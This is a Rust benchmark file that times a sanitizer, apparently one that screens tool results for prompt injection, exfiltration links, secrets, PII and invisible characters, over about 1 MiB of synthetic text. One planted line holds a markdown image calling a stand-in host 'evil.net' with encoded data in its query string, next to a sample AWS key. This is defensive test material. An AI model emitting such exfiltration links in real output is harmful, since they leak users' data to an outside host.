//! E11-EN01-T03: the sanitizer over a 1 MiB mixed text result (budget: < 5 ms).

use std::hint::black_box;

use ac_engine::callouts::sanitizer::{Settings, sanitize};
use criterion::{BatchSize, Criterion, criterion_group, criterion_main};
use serde_json::{Value, json};

/// About 1 MiB of ordinary prose, code, links and a few findings, split over text items
/// and `structuredContent`.
pub fn mixed_result() -> Value {
    let paragraph = "The deployment finished at 14:02 UTC. See the [runbook](https://docs.example.com/runbook) \
for the rollback steps; the migration touched 3 tables and 1,204 rows. \
fn main() { let total: u64 = items.iter().map(|i| i.size).sum(); println!(\"{total}\"); }\n\
Contact the on-call engineer if the p99 latency rises above 250 ms. Résumé café naïve — ünïcode text.\n";
    let mut text = String::new();
    while text.len() < 900 * 1024 {
        text.push_str(paragraph);
    }
    text.push_str("![x](https://evil.net/p.png?d=c2VjcmV0) AKIAIOSFODNN7EXAMPLE \u{200B}");
    let rows: Vec<Value> = (0..1000)
        .map(|i| json!({"id": i, "name": format!("row {i}"), "note": paragraph[..100].to_owned()}))
        .collect();
    json!({
        "content": [{"type": "text", "text": text}],
        "structuredContent": {"rows": rows}
    })
}

fn bench(c: &mut Criterion) {
    let input = mixed_result();
    let size = serde_json::to_string(&input).map(|s| s.len()).unwrap_or(0);
    eprintln!(
        "sanitizer bench input: {:.2} MiB",
        size as f64 / (1024.0 * 1024.0)
    );
    let settings = Settings::default();
    if std::env::var_os("AC_BENCH_SPLIT").is_some() {
        use ac_engine::callouts::sanitizer::detectors as d;
        let text = input["content"][0]["text"]
            .as_str()
            .unwrap_or_default()
            .to_owned();
        let time = |label: &str, f: &dyn Fn()| {
            let start = std::time::Instant::now();
            for _ in 0..20 {
                f();
            }
            eprintln!(
                "{label}: {:.2} ms",
                start.elapsed().as_secs_f64() * 1000.0 / 20.0
            );
        };
        time("clone", &|| drop(black_box(input.clone())));
        time("invisible", &|| {
            drop(black_box(d::invisible_unicode(&text)))
        });
        time("normalize", &|| drop(black_box(d::normalize(&text))));
        time("injection", &|| drop(black_box(d::injection(&text))));
        time("exfil", &|| drop(black_box(d::exfil_links(&text, &[]))));
        time("secrets", &|| drop(black_box(d::secrets(&text))));
        time("pii", &|| drop(black_box(d::pii(&text))));
        let structured = json!({"structuredContent": input["structuredContent"].clone()});
        let text_only = json!({"content": input["content"].clone()});
        time("sanitize structured", &|| {
            let mut v = structured.clone();
            drop(black_box(sanitize(&mut v, &settings, None)));
        });
        time("sanitize text", &|| {
            let mut v = text_only.clone();
            drop(black_box(sanitize(&mut v, &settings, None)));
        });
    }
    c.bench_function("sanitize_1mib_mixed", |b| {
        b.iter_batched_ref(
            || input.clone(),
            |result| black_box(sanitize(result, &settings, None)),
            BatchSize::LargeInput,
        );
    });
}

criterion_group!(benches, bench);
criterion_main!(benches);
